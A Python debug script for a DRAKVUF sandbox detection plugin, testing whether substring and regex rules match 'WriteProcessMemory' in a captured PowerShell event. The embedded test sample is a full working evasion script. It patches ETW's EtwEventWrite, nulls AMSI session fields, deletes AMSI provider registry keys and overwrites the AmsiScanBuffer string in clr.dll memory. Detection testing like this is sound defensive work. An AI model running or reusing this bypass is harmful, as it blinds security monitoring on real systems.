#!/usr/bin/env python3
"""Test script to debug regex matching issue with PowerShellScriptEvent."""

import sys
sys.path.insert(0, '/opt/drakvuf-sandbox/detection-plugin')

from drakrun.analyzer.postprocessing.plugins.detection.models import PowerShellScriptEvent
from drakrun.analyzer.postprocessing.plugins.detection.expr import f, FieldCondition

# Create a test event
test_event = PowerShellScriptEvent(
    evtid=1,
    timestamp="test",
    pid=1234,
    process_name="test.exe",
    script_content= '''0x166c1927f98:"$PAGE_READONLY = 0x02\\n$PAGE_READWRITE = 0x04\\n$PAGE_EXECUTE_READWRI
TE = 0x40\\n$PAGE_EXECUTE_READ = 0x20\\n$PAGE_GUARD = 0x100\\n$MEM_COMMIT = 0x1000\\n$MAX_PATH = 260\\n\\nfunction IsReadable($protect, $state) {\\n    return ((($protect -band $PAGE_READONLY) -eq $PAGE_READONLY -or ($protect -band $PAGE_READWRITE) -eq $PAGE_READWRITE -or 
($protect -band $PAGE_EXECUTE_READWRITE) -eq $PAGE_EXECUTE_READWRITE -or ($protect -band $PAGE_EXECUTE_READ) -eq $PAGE_EXECUTE_READ) -and ($protect -band $PAGE_GUARD) -ne $PAGE_GUARD -and ($state -band $MEM_COMMIT) -eq $MEM_COMMIT)\\n}\\n\\nif ($PSVersionTable.PSVersion.Ma
jor -gt 2) {\\n    $DynAssembly = New-Object System.Reflection.AssemblyName(\\"Win32\\")\\n    $AssemblyBuilder = [AppDomain]::CurrentDomain.DefineDynamicAssembly($DynAssembly, [Reflection.Emit.AssemblyBuilderAccess]::Run)\\n    $ModuleBuilder = $AssemblyBuilder.DefineDyna
micModule(\\"Win32\\", $False)\\n\\n    $TypeBuilder = $ModuleBuilder.DefineType(\\"Win32.MEMORY_INFO_BASIC\\", [System.Reflection.TypeAttributes]::Public + [System.Reflection.TypeAttributes]::Sealed + [System.Reflection.TypeAttributes]::SequentialLayout, [System.ValueType
])\\n    [void]$TypeBuilder.DefineField(\\"BaseAddress\\", [IntPtr], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"AllocationBase\\", [IntPtr], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"Alloc
ationProtect\\", [Int32], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"RegionSize\\", [IntPtr], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"State\\", [Int32], [System.Reflection.FieldAttribute
s]::Public)\\n    [void]$TypeBuilder.DefineField(\\"Protect\\", [Int32], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"Type\\", [Int32], [System.Reflection.FieldAttributes]::Public)\\n    $MEMORY_INFO_BASIC_STRUCT = $TypeBuilder.Creat
eType()\\n\\n    $TypeBuilder = $ModuleBuilder.DefineType(\\"Win32.SYSTEM_INFO\\", [System.Reflection.TypeAttributes]::Public + [System.Reflection.TypeAttributes]::Sealed + [System.Reflection.TypeAttributes]::SequentialLayout, [System.ValueType])\\n    [void]$TypeBuilder.D
efineField(\\"wProcessorArchitecture\\", [UInt16], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"wReserved\\", [UInt16], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"dwPageSize\\", [UInt32], [Sy
stem.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"lpMinimumApplicationAddress\\", [IntPtr], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"lpMaximumApplicationAddress\\", [IntPtr], [System.Reflection.Fie
ldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"dwActiveProcessorMask\\", [IntPtr], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"dwNumberOfProcessors\\", [UInt32], [System.Reflection.FieldAttributes]::Public)\\n    [vo
id]$TypeBuilder.DefineField(\\"dwProcessorType\\", [UInt32], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"dwAllocationGranularity\\", [UInt32], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"wPro
cessorLevel\\", [UInt16], [System.Reflection.FieldAttributes]::Public)\\n    [void]$TypeBuilder.DefineField(\\"wProcessorRevision\\", [UInt16], [System.Reflection.FieldAttributes]::Public)\\n    $SYSTEM_INFO_STRUCT = $TypeBuilder.CreateType()\\n\\n    $TypeBuilder = $Modul
eBuilder.DefineType(\\"Win32.Kernel32\\", \\"Public, Class\\")\\n    $DllImportConstructor = [Runtime.InteropServices.DllImportAttribute].GetConstructor(@([String]))\\n    $SetLastError = [Runtime.InteropServices.DllImportAttribute].GetField(\\"SetLastError\\")\\n    $SetL
astErrorCustomAttribute = New-Object Reflection.Emit.CustomAttributeBuilder($DllImportConstructor, \\"kernel32.dll\\", [Reflection.FieldInfo[]]@($SetLastError), @($True))\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"VirtualProtect\\", \\"kernel32.dll\\", (
[Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [bool], [Type[]]@([IntPtr], [IntPtr], [Int32], [Int32].MakeByRefType()), [Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServi
ces.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"GetCurrentProcess\\", \\"kernel32.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Stat
ic), [Reflection.CallingConventions]::Standard, [IntPtr], [Type[]]@(), [Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $PInvokeMethod = $TypeBuilder
.DefinePInvokeMethod(\\"VirtualQuery\\", \\"kernel32.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [IntPtr], [Type[]]@([IntPtr], [Win32.MEMORY_INFO_BASIC].MakeByRefType(), [uint32]), [
Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"GetSystemInfo\\", \\"kernel32.dll\\", ([Reflecti
on.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [void], [Type[]]@([Win32.SYSTEM_INFO].MakeByRefType()), [Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    
$PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"GetMappedFileName\\", \\"psapi.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConve
ntions]::Standard, [Int32], [Type[]]@([IntPtr], [IntPtr], [System.Text.StringBuilder], [uint32]), [Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $P
InvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"ReadProcessMemory\\", \\"kernel32.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [Int32], [Type[]]@([IntPtr], [IntPtr], [byte[]], [int
], [int].MakeByRefType()), [Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"WriteProcessMemory\\
", \\"kernel32.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [Int32], [Type[]]@([IntPtr], [IntPtr], [byte[]], [int], [int].MakeByRefType()), [Runtime.InteropServices.CallingConvention]
::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"GetProcAddress\\", \\"kernel32.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflec
tion.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [IntPtr], [Type[]]@([IntPtr], [string]), [Runtime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAtt
ribute)\\n\\n    $PInvokeMethod = $TypeBuilder.DefinePInvokeMethod(\\"GetModuleHandle\\", \\"kernel32.dll\\", ([Reflection.MethodAttributes]::Public -bor [Reflection.MethodAttributes]::Static), [Reflection.CallingConventions]::Standard, [IntPtr], [Type[]]@([string]), [Runt
ime.InteropServices.CallingConvention]::Winapi, [Runtime.InteropServices.CharSet]::Auto)\\n    $PInvokeMethod.SetCustomAttribute($SetLastErrorCustomAttribute)\\n\\n    $Kernel32 = $TypeBuilder.CreateType()\\n\\n    try { $ExecutionContext.SessionState.LanguageMode = \'Full
Language\' } catch { }\\n    try { Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser -Force -ErrorAction SilentlyContinue } catch { }\\n\\n    $etwAddr = [Win32.Kernel32]::GetProcAddress([Win32.Kernel32]::GetModuleHandle(\\"ntdll.dll\\"), \\"EtwEventWrite\\")\
\n    if ($etwAddr -ne [IntPtr]::Zero) {\\n        $oldProtect = 0\\n        $patchSize = if ([Environment]::Is64BitProcess) { 1 } else { 3 }\\n        $patchBytes = if ([Environment]::Is64BitProcess) { @(0xC3) } else { @(0xC2, 0x14, 0x00) }\\n        if ([Win32.Kernel32]:
:VirtualProtect($etwAddr, $patchSize, 0x40, [ref]$oldProtect)) {\\n            [System.Runtime.InteropServices.Marshal]::Copy($patchBytes, 0, $etwAddr, $patchSize)\\n            [Win32.Kernel32]::VirtualProtect($etwAddr, $patchSize, $oldProtect, [ref]$oldProtect)\\n       
 }\\n    }\\n\\n    try {\\n        $amsiUtils = [Ref].Assembly.GetType(\'System.Management.Automation.AmsiUtils\')\\n        if ($amsiUtils) {\\n            $amsiUtils.GetField(\'amsiSession\',\'NonPublic,Static\').SetValue($null, $null)\\n            $amsiUtils.GetField(
\'amsiContext\',\'NonPublic,Static\').SetValue($null, [IntPtr]::Zero)\\n        }\\n    } catch { }\\n\\n    try {\\n        if (Test-Path \'HKLM:\\\\SOFTWARE\\\\Microsoft\\\\AMSI\\\\Providers\' -ErrorAction SilentlyContinue) {\\n            Get-ChildItem \'HKLM:\\\\SOFTWA
RE\\\\Microsoft\\\\AMSI\\\\Providers\' -ErrorAction SilentlyContinue | ForEach-Object { Remove-Item $_.PSPath -Recurse -Force -ErrorAction SilentlyContinue }\\n        }\\n    } catch { }\\n\\n    $a = \\"Ams\\"\\n    $b = \\"iSc\\"\\n    $c = \\"anBuf\\"\\n    $d = \\"fer
\\"\\n    $signature = [System.Text.Encoding]::UTF8.GetBytes($a + $b + $c + $d)\\n    $hProcess = [Win32.Kernel32]::GetCurrentProcess()\\n    $sysInfo = New-Object Win32.SYSTEM_INFO\\n    [void][Win32.Kernel32]::GetSystemInfo([ref]$sysInfo)\\n\\n    $clrModules = [System.C
ollections.ArrayList]::new()\\n    $address = [IntPtr]::Zero\\n    $memInfo = New-Object Win32.MEMORY_INFO_BASIC\\n    $pathBuilder = New-Object System.Text.StringBuilder $MAX_PATH\\n    $maxAddr = $sysInfo.lpMaximumApplicationAddress.ToInt64()\\n    \\n    while ($address
.ToInt64() -lt $maxAddr) {\\n        $queryResult = [Win32.Kernel32]::VirtualQuery($address, [ref]$memInfo, [System.Runtime.InteropServices.Marshal]::SizeOf($memInfo))\\n        if ($queryResult) {\\n            if ((IsReadable $memInfo.Protect $memInfo.State) -and ($memIn
fo.RegionSize.ToInt64() -gt 0x1000)) {\\n                [void]$pathBuilder.Clear()\\n                $mappedResult = [Win32.Kernel32]::GetMappedFileName($hProcess, $memInfo.BaseAddress, $pathBuilder, $MAX_PATH)\\n                if ($mappedResult -gt 0) {\\n              
      if ($pathBuilder.ToString().EndsWith(\\"clr.dll\\", [StringComparison]::InvariantCultureIgnoreCase)) {\\n                        [void]$clrModules.Add($memInfo)\\n                    }\\n                }\\n            }\\n        }\\n        $address = New-Object In
tPtr($memInfo.BaseAddress.ToInt64() + $memInfo.RegionSize.ToInt64())\\n    }\\n\\n    $maxBufferSize = 0x100000\\n    $sigLen = $signature.Length\\n    $buffer = New-Object byte[] $maxBufferSize\\n    $replacement = New-Object byte[] $sigLen\\n    $bytesRead = 0\\n    $byt
esWritten = 0\\n    \\n    foreach ($region in $clrModules) {\\n        $regionSize = $region.RegionSize.ToInt64()\\n        $processed = 0\\n        \\n        while ($processed -lt $regionSize) {\\n            $chunkSize = [Math]::Min($maxBufferSize, $regionSize - $proce
ssed)\\n            $currentAddr = [IntPtr]::Add($region.BaseAddress, $processed)\\n            \\n            $readResult = [Win32.Kernel32]::ReadProcessMemory($hProcess, $currentAddr, $buffer, $chunkSize, [ref]$bytesRead)\\n            if ($readResult -and $bytesRead -gt
 $sigLen) {\\n                $searchLimit = $bytesRead - $sigLen\\n                \\n                for ($k = 0; $k -le $searchLimit; $k += 4) {\\n                    if ($buffer[$k] -eq $signature[0]) {\\n                        $found = $true\\n                       
 for ($m = 1; $m -lt $sigLen; $m++) {\\n                            if ($buffer[$k + $m] -ne $signature[$m]) {\\n                                $found = $false\\n                                break\\n                            }\\n                        }\\n          
              \\n                        if ($found) {\\n                            $targetAddr = [IntPtr]::Add($currentAddr, $k)\\n                            $oldProtect = 0\\n                            \\n                            $protectResult = [Win32.Kernel32]::
VirtualProtect($targetAddr, $sigLen, $PAGE_EXECUTE_READWRITE, [ref]$oldProtect)\\n                            if ($protectResult) {\\n                                [void][Win32.Kernel32]::WriteProcessMemory($hProcess, $targetAddr, $replacement, $sigLen, [ref]$bytesWritte
n)\\n                                [void][Win32.Kernel32]::VirtualProtect($targetAddr, $sigLen, $oldProtect, [ref]$oldProtect)\\n                                return\\n                            }\\n                        }\\n                    }\\n                }
\\n            }\\n            $processed += $chunkSize\\n        }\\n    }\\n}"''',
)

print("Test event created:")
print(f"  script_content: {test_event.script_content}")
print()

# Test 1: icontains (working)
print("Test 1: icontains('WriteProcessMemory')")
contains_condition = f.script_content.icontains("WriteProcessMemory")
result = contains_condition.evaluate(test_event)
print(f"  Condition: {contains_condition}")
print(f"  Result: {result}")
print(f"  Expected: True")
print(f"  PASS" if result else "  FAIL")
print()

# Test 2: ire with pattern (not working)
print("Test 2: ire('.*WriteProcessMemory.*')")
regex_condition = f.script_content.ire(".*WriteProcessMemory.*")
result = regex_condition.evaluate(test_event)
print(f"  Condition: {regex_condition}")
print(f"  Result: {result}")
print(f"  Expected: True")
print(f"  PASS" if result else "  FAIL")
print()

# Test 3: Check condition internals
print("Test 3: Condition internals")
print(f"  op: {regex_condition.op}")
print(f"  value: {regex_condition.value}")
print(f"  path: {regex_condition.path}")
print(f"  _compiled_regex: {regex_condition._compiled_regex}")
print(f"  _pattern_id: {regex_condition._pattern_id}")
print()

# Test 4: Test regex compilation directly
import re
pattern = ".*WriteProcessMemory.*"
test_string = test_event.script_content

print("Test 4: Direct regex matching")
print(f"  Pattern: {pattern}")
print(f"  String: {test_string}")

# Test with re.search (case-insensitive)
match = re.search(pattern, test_string, re.IGNORECASE)
print(f"  re.search result: {match}")
print(f"  Match found: {bool(match)}")

# Test with compiled regex
compiled = re.compile(pattern, re.IGNORECASE)
match2 = compiled.search(test_string)
print(f"  compiled.search result: {match2}")
print(f"  Match found: {bool(match2)}")
print()

# Test 5: Check multi-pattern matcher
print("Test 5: Multi-pattern matcher")
from drakrun.analyzer.postprocessing.plugins.detection.expr import _multi_pattern_matcher

print(f"  Pattern registered: {pattern in _multi_pattern_matcher._patterns}")
if pattern in _multi_pattern_matcher._patterns:
    pattern_id = _multi_pattern_matcher._patterns[pattern]
    print(f"  Pattern ID: {pattern_id}")
    print(f"  Matches: {_multi_pattern_matcher.match(test_string)}")
    print(f"  Pattern ID in matches: {pattern_id in _multi_pattern_matcher.match(test_string)}")
print()

# Test 6: Try without .*.
print("Test 6: ire without .*")
simple_regex = f.script_content.ire("WriteProcessMemory")
result = simple_regex.evaluate(test_event)
print(f"  Condition: {simple_regex}")
print(f"  Result: {result}")
print(f"  Expected: True")
print(f"  PASS" if result else "  FAIL")
print()

# Test 7: Check hyperscan availability
print("Test 7: Hyperscan availability")
try:
    import hyperscan
    print("  Hyperscan: AVAILABLE")
except ImportError:
    print("  Hyperscan: NOT AVAILABLE (using standard regex)")
print()
